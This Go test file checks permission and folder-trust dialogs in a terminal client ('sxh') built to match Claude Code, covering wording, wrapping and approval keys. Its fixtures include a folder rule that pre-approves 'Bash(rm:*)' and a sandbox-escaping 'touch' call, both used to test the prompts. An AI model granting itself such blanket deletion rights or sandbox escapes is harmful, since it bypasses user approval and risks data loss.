	s.Load(state.Snapshot{Session: state.SessionInfo{ID: "ses-1"}})
	e := env(s, "permission_rules")
	d := NewPermissions(PermissionsOptions{CanEdit: true, Workspace: "/w", AutoMode: true})
	d.SetRules(rulesList(), 0)
	if got := plain(d.View(e, 100, 30)); !strings.Contains(got, "\n  sxh won't ask to use these tools. Rules off in auto mode are hidden.\n") {
		t.Fatalf("allow intro:\n%s", got)
	}
	// The other tabs keep their sentences.
	act(t, e, d, key("right"))
	if got := plain(d.View(e, 100, 30)); !strings.Contains(got, "sxh will always ask for confirmation before using these tools.") {
		t.Fatalf("ask intro:\n%s", got)
	}
	// Without auto mode: the plain sentence.
	d = NewPermissions(PermissionsOptions{CanEdit: true, Workspace: "/w"})
	d.SetRules(rulesList(), 0)
	if got := plain(d.View(e, 100, 30)); !strings.Contains(got, "sxh won't ask before using allowed tools.") || strings.Contains(got, "auto mode") {
		t.Fatalf("allow intro without auto mode:\n%s", got)
	}
	// In auto mode a rule that is off there is not listed; in another
	// mode it is.
	list := rulesList()
	list.Rules = append(list.Rules, Rule{ID: "r-off", Effect: "allow", ToolPattern: "Bash", ResourcePattern: "python:*", Scope: "workspace", AutoOff: true})
	for _, c := range []struct {
		mode  string
		shown bool
	}{{"auto", false}, {"default", true}} {
		l := list
		l.Mode = c.mode
		d = NewPermissions(PermissionsOptions{CanEdit: true, Workspace: "/w", AutoMode: true})
		d.SetRules(l, 0)
		if got := plain(d.View(e, 100, 30)); strings.Contains(got, "python") != c.shown {
			t.Fatalf("mode %s: rule shown = %v:\n%s", c.mode, !c.shown, got)
		}
	}
}

// Claude Code 2.1.353 (live, captures cc-2.1.353/trust and the width
// probes in its NOTES.md): the warning and its link share a row from 97
// columns; the address has its own row at 64-96; "Learn more" alone
// follows the warning at 52-63 and has its own row below. A path or an
// "Opened from" row wider than the screen less four goes behind a dim
// bar, the path cut at that width, "Opened from" wrapped at words.
func TestTrustDialogWidthsAsClaudeCode(t *testing.T) {
	e := env(nil)
	info := TrustInfo{Path: "/w/p", Required: true, Disclosures: &TrustDisclosures{SettingsFiles: []string{".sxh/settings.json"}}}
	for _, c := range []struct {
		w    int
		want string
	}{
		{120, "\n Files here can run code without asking. Learn more: https://code.claude.com/docs/en/permissions\n\n ❯ No, exit"},
		{97, "\n Files here can run code without asking. Learn more: https://code.claude.com/docs/en/permissions\n\n ❯ No, exit"},
		{96, "\n Files here can run code without asking.\n Learn more: https://code.claude.com/docs/en/permissions\n\n ❯ No, exit"},
		{64, "\n Files here can run code without asking.\n Learn more: https://code.claude.com/docs/en/permissions\n\n ❯ No, exit"},
		{63, "\n Files here can run code without asking. Learn more\n\n ❯ No, exit"},
		{52, "\n Files here can run code without asking. Learn more\n\n ❯ No, exit"},
		{51, "\n Files here can run code without asking.\n Learn more\n\n ❯ No, exit"},
		{50, "\n Files here can run code without asking.\n Learn more\n\n ❯ No, exit"},
	} {
		got := plain(NewTrust(info, "/home/dev").View(e, c.w, 40))
		if !strings.Contains(got, " /w/p\n"+c.want) {
			t.Errorf("%d columns:\n%s", c.w, got)
		}
		checkWidth(t, NewTrust(info, "/home/dev").View(e, c.w, 40), c.w)
	}
	// The link's target is the section on workspace trust.
	eh := e
	eh.Hyperlinks = true
	if raw := strings.Join(NewTrust(info, "/home/dev").View(eh, 120, 40), "\n"); !strings.Contains(raw, "https://code.claude.com/docs/en/permissions#project-allow-rules-and-workspace-trust") {
		t.Fatalf("link target:\n%q", raw)
	}
	long := TrustInfo{Path: "/var/tmp/cc353/d1/p/a-very-long-folder-name-that-goes-on/and-on-for-more-than-fifty-columns", Required: true}
	if got := plain(NewTrust(long, "/home/dev").View(e, 95, 40)); !strings.Contains(got, "\n\n /var/tmp/cc353/d1/p/a-very-long-folder-name-that-goes-on/and-on-for-more-than-fifty-columns\n\n") {
		t.Fatalf("95 columns:\n%s", got)
	}
	if got := plain(NewTrust(long, "/home/dev").View(e, 94, 40)); !strings.Contains(got, "\n\n │ /var/tmp/cc353/d1/p/a-very-long-folder-name-that-goes-on/and-on-for-more-than-fifty-column\n │ s\n\n") {
		t.Fatalf("94 columns:\n%s", got)
	}
	if got := plain(NewTrust(long, "/home/dev").View(e, 50, 40)); !strings.Contains(got, "\n\n │ /var/tmp/cc353/d1/p/a-very-long-folder-name-th\n │ at-goes-on/and-on-for-more-than-fifty-columns\n\n Files here can run code without asking.\n Learn more\n") {
		t.Fatalf("50 columns:\n%s", got)
	}
	wt := TrustInfo{Path: "/var/tmp/cc353/d1/p/w2-with-a-long-name", RepoRoot: "/var/tmp/cc353/d1/p/r", Required: true}
	if got := plain(NewTrust(wt, "/home/dev").View(e, 50, 40)); !strings.Contains(got, " Trust this repository?\n\n │ /var/tmp/cc353/d1/p/r\n │ Opened from\n │ /var/tmp/cc353/d1/p/w2-with-a-long-name\n\n Files here") {
		t.Fatalf("worktree at 50 columns:\n%s", got)
	}
	if got := plain(NewTrust(wt, "/home/dev").View(e, 64, 40)); !strings.Contains(got, "\n\n /var/tmp/cc353/d1/p/r\n Opened from /var/tmp/cc353/d1/p/w2-with-a-long-name\n\n Files here can run code without asking.\n Learn more: https://code.claude.com/docs/en/permissions\n") {
		t.Fatalf("worktree at 64 columns:\n%s", got)
	}
}

// Claude Code 2.1.353 (live, captures cc-2.1.353/trust/trust-inh): a
// folder trusted only through a folder above it, whose settings
// pre-approve tools, asks at start with "No, continue without its
// permissions" first; the rules are not listed; No and Esc go on
// (nothing recorded), Yes records the folder itself.
func TestTrustDialogInheritedRules(t *testing.T) {
	e := env(nil)
	info := TrustInfo{Path: "/w/r/sub", Trusted: true, Decided: true, Inherited: true, Required: true, Disclosures: &TrustDisclosures{
		AllowRules:    TrustGrants{Count: 1, Items: []string{"Bash(rm:*)"}, Sources: []string{".sxh/settings.json"}},
		HookSources:   []string{".sxh/settings.json"},
		SettingsFiles: []string{".sxh/settings.json"},
	}}
	if !info.InheritedRules() || !info.Continues() || info.TrustPath() != "/w/r/sub" {
		t.Fatalf("InheritedRules=%v Continues=%v TrustPath=%q", info.InheritedRules(), info.Continues(), info.TrustPath())
	}
	got := plain(NewTrust(info, "/home/dev").View(e, 120, 40))
	want := "\n Trust this folder?\n\n /w/r/sub\n\n An earlier Yes doesn't cover it. Yes lets it pre-approve tools, add folders and run header commands.\n" +
		" Files here can run code without asking. Learn more: https://code.claude.com/docs/en/permissions\n\n" +
		" ❯ No, continue without its permissions\n   Yes, I trust this folder\n\n enter to confirm · esc to cancel"
	if !strings.HasSuffix(got, want) || strings.Contains(got, "Bash(rm") {
		t.Fatalf("want\n%s\nin\n%s", want, got)
	}
	// The same folder below an untrusted repository still asks about
	// its own rules, with its own path.
	below := info
	below.RepoRoot = "/w/r"
	if got := plain(NewTrust(below, "/home/dev").View(e, 120, 40)); !strings.HasSuffix(got, want) || strings.Contains(got, "Opened from") {
		t.Fatalf("below a repository:\n%s", got)
	}
	if m, ok := act(t, e, NewTrust(info, "/home/dev"), key("esc")).(TrustDecisionMsg); !ok || !m.Continue || m.Trusted {
		t.Fatalf("esc = %#v", m)
	}
	d := NewTrust(info, "/home/dev")
	act(t, e, d, key("down"))
	if m, ok := act(t, e, d, key("enter")).(TrustDecisionMsg); !ok || !m.Trusted || m.Path != "/w/r/sub" {
		t.Fatalf("yes = %#v", m)
	}
	// Without rules of its own, a folder trusted through a parent is not asked about.
	info.Disclosures.AllowRules = TrustGrants{}
	if info.InheritedRules() {
		t.Fatal("hooks alone asked")
	}
}

// TrustText is the linear interface's form: Claude Code 2.1.353's
// screen reader rows (live: "Permission Required: Trust this
// repository?", "> <root>", "> Opened from <cwd>", the warning, the
// link with its address).
func TestTrustTextAsClaudeCode(t *testing.T) {
	for _, c := range []struct {
		info TrustInfo
		want string
	}{
		{TrustInfo{Path: "/w/p", Disclosures: &TrustDisclosures{HookSources: []string{".sxh/settings.json"}}},
			"Trust this folder?|/w/p|Files here can run code without asking.|Learn more: https://code.claude.com/docs/en/permissions"},
		{TrustInfo{Path: "/w/w2", RepoRoot: "/w/r"},
			"Trust this repository?|/w/r|Opened from /w/w2|Files here can run code without asking.|Learn more: https://code.claude.com/docs/en/permissions"},
		{TrustInfo{Path: "/home/dev", Home: true},
			"Trust this folder?|/home/dev|This is your home folder, so Yes lasts for this session only.|Files here can run code without asking.|Learn more: https://code.claude.com/docs/en/permissions"},
		{TrustInfo{Path: "/home/dev/x", RepoRoot: "/home/dev", RepoHoldsHome: true},
			"Trust this repository and your home folder?|/home/dev|Opened from /home/dev/x|Files here can run code without asking.|Learn more: https://code.claude.com/docs/en/permissions"},
		{TrustInfo{Path: "/w/r/sub", RepoRoot: "/w/r", Trusted: true, RepoHigherUp: []string{"/w/r"}},
			"Trust this repository?|/w/r|An earlier Yes doesn't cover it.|Files here can run code without asking.|Learn more: https://code.claude.com/docs/en/permissions"},
	} {
		if got := strings.Join(TrustText(c.info, "/home/dev"), "|"); got != c.want {
			t.Errorf("%#v:\n%s\nwant\n%s", c.info, got, c.want)
		}
	}
}

// PERM-17: the prompt of a call that leaves the sandbox shows why the
// command needs approval behind a bar, wrapped as Claude Code 2.1.351
// wraps it at 120 columns, and no "Run outside of the sandbox" line
// (docs/cc-parity/captures/cc-2.1.351/sandbox/tui/escape-plain.txt).
func TestPermissionUnsandboxedExplainer(t *testing.T) {
	for _, tc := range []struct{ reason, want string }{
		{"Run outside of the sandbox\ntouch in '/var/tmp/sbx/cc/proj/plain-escape.txt' needs approval. The path is inside the working directories for this session ('/var/tmp/sbx/cc/proj'), and Claude Code asks before a shell command creates, changes or removes files there.",
			"╌\n\n │ touch in '/var/tmp/sbx/cc/proj/plain-escape.txt' needs approval. The path is inside the working directories for\n │ this session ('/var/tmp/sbx/cc/proj'), and Claude Code asks before a shell command creates, changes or removes\n │ files there.\n\n Do you want to proceed?"},
		{"Run outside of the sandbox", "╌\n\n Do you want to proceed?"},
	} {
		s := richSession(t, "Bash", map[string]any{"command": "touch plain-escape.txt", "dangerouslyDisableSandbox": true}, state.Approval{
			ApprovalPrompt: state.ApprovalPrompt{Reason: tc.reason}})
		e := env(s)
		p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
		var rows []string
		for _, l := range strings.Split(plain(p.View(e, 120, 40)), "\n") {
			rows = append(rows, strings.TrimRight(l, " "))
		}
		got := strings.Join(rows, "\n")
		if !strings.Contains(got, tc.want) || strings.Contains(got, "Run outside of the sandbox") {
			t.Fatalf("unsandboxed prompt:\n%s\nwant:\n%s", got, tc.want)
		}
	}
}

// TestPermissionPastedSignInURL: the approval of a sign-in URL Claude
// submitted (Claude Code 2.1.354, live: captures
// cc-2.1.354/mcp-signin/screens-paste.txt): No first and selected, no
// numbers, no rule; the warning under the description.
func TestPermissionPastedSignInURL(t *testing.T) {
	const warning = "sxh submitted this URL. Approve only if you started this sign-in and just copied it from your own browser. A URL from anywhere else can connect this server to someone else's account."
	s := richSession(t, "mcp__osrv__complete_authentication", map[string]any{"callback_url": "http://localhost:50260/callback?code=code-123&state=abc"}, state.Approval{ApprovalPrompt: state.ApprovalPrompt{
		Title: "Tool use", Reason: warning,
		About:        &state.ToolAbout{Name: "osrv — Complete Authentication", Description: "Finishes signing in to osrv.", DefaultNo: true},
		GrantOptions: []state.GrantOption{{Scope: "once", Label: "Yes"}},
	}})
	e := env(s, GateGrantScopes)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	want := strings.Join([]string{
		" Tool use",
		" osrv — Complete Authentication Tool: (MCP)",
		strings.Repeat("╌", 120),
		" callback_url:",
		"   │ http://localhost:50260/callback?code=code-123&state=abc",
		strings.Repeat("╌", 120),
		" About the osrv — Complete Authentication Tool:",
		" │ Finishes signing in to osrv.",
		"",
		" │ sxh submitted this URL. Approve only if you started this sign-in and just copied it from your own browser. A URL from",
		" │ anywhere else can connect this server to someone else's account.",
		"",
		" Do you want to proceed?",
		" ❯ No",
		"   Yes",
		"",
		" tab to amend · esc to cancel",
	}, "\n")
	if got := plain(p.View(e, 120, 40)); !strings.HasSuffix(got, want) {
		t.Fatalf("view:\n%s\n--- want\n%s", got, want)
	}
	if d, ok := act(t, e, p, key("enter")).(DecideIntent); !ok || d.Approve || !d.CancelTurn {
		t.Fatalf("Enter alone = %#v", d)
	}
	p = NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	act(t, e, p, key("down"))
	if d, ok := act(t, e, p, key("enter")).(DecideIntent); !ok || !d.Approve {
		t.Fatalf("Yes = %#v", d)
	}
}

// TestCompactJSONKeepsURLs: a URL argument shows its & as it is.
func TestCompactJSONKeepsURLs(t *testing.T) {
	if got := compactJSON([]byte(`{"url":"http://x/?a=1\u0026b=2","n":3}`)); got != `n: 3, url: "http://x/?a=1&b=2"` {
		t.Fatalf("args = %s", got)
	}
}

// TestPermissionMCPNoArguments: an MCP call without arguments has no
// box, and an answer too long for the row names "this tool" (Claude Code
// 2.1.354, live: captures cc-2.1.354/mcp-signin/screens-browser.txt).
func TestPermissionMCPNoArguments(t *testing.T) {
	dir := "/home/user/" + strings.Repeat("long/", 14) + "ws"
	s := richSession(t, "mcp__osrv__hello", map[string]any{}, state.Approval{ApprovalPrompt: state.ApprovalPrompt{
		Title: "Tool use",
		About: &state.ToolAbout{Name: "osrv — Hello", Description: "Says hello"},
		GrantOptions: []state.GrantOption{{Scope: "once", Label: "Yes"},
			{Scope: "local", Label: "Yes, and don't ask again for osrv — Hello commands in " + dir}},
	}})
	e := env(s, GateGrantScopes)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	want := strings.Join([]string{
		" Tool use",
		" osrv — Hello Tool: (MCP)",
		"",
		" About the osrv — Hello Tool:",
		" │ Says hello",
		"",
		" │ This tool: osrv — Hello",
		" Do you want to proceed?",
		" ❯ 1. Yes",
		"   2. Yes, and don't ask again for this tool in this project",
		"   3. No",
		"",
		" tab to amend · esc to cancel",
	}, "\n")
	if got := plain(p.View(e, 120, 40)); !strings.HasSuffix(got, want) {
		t.Fatalf("view:\n%s\n--- want\n%s", got, want)
	}
}
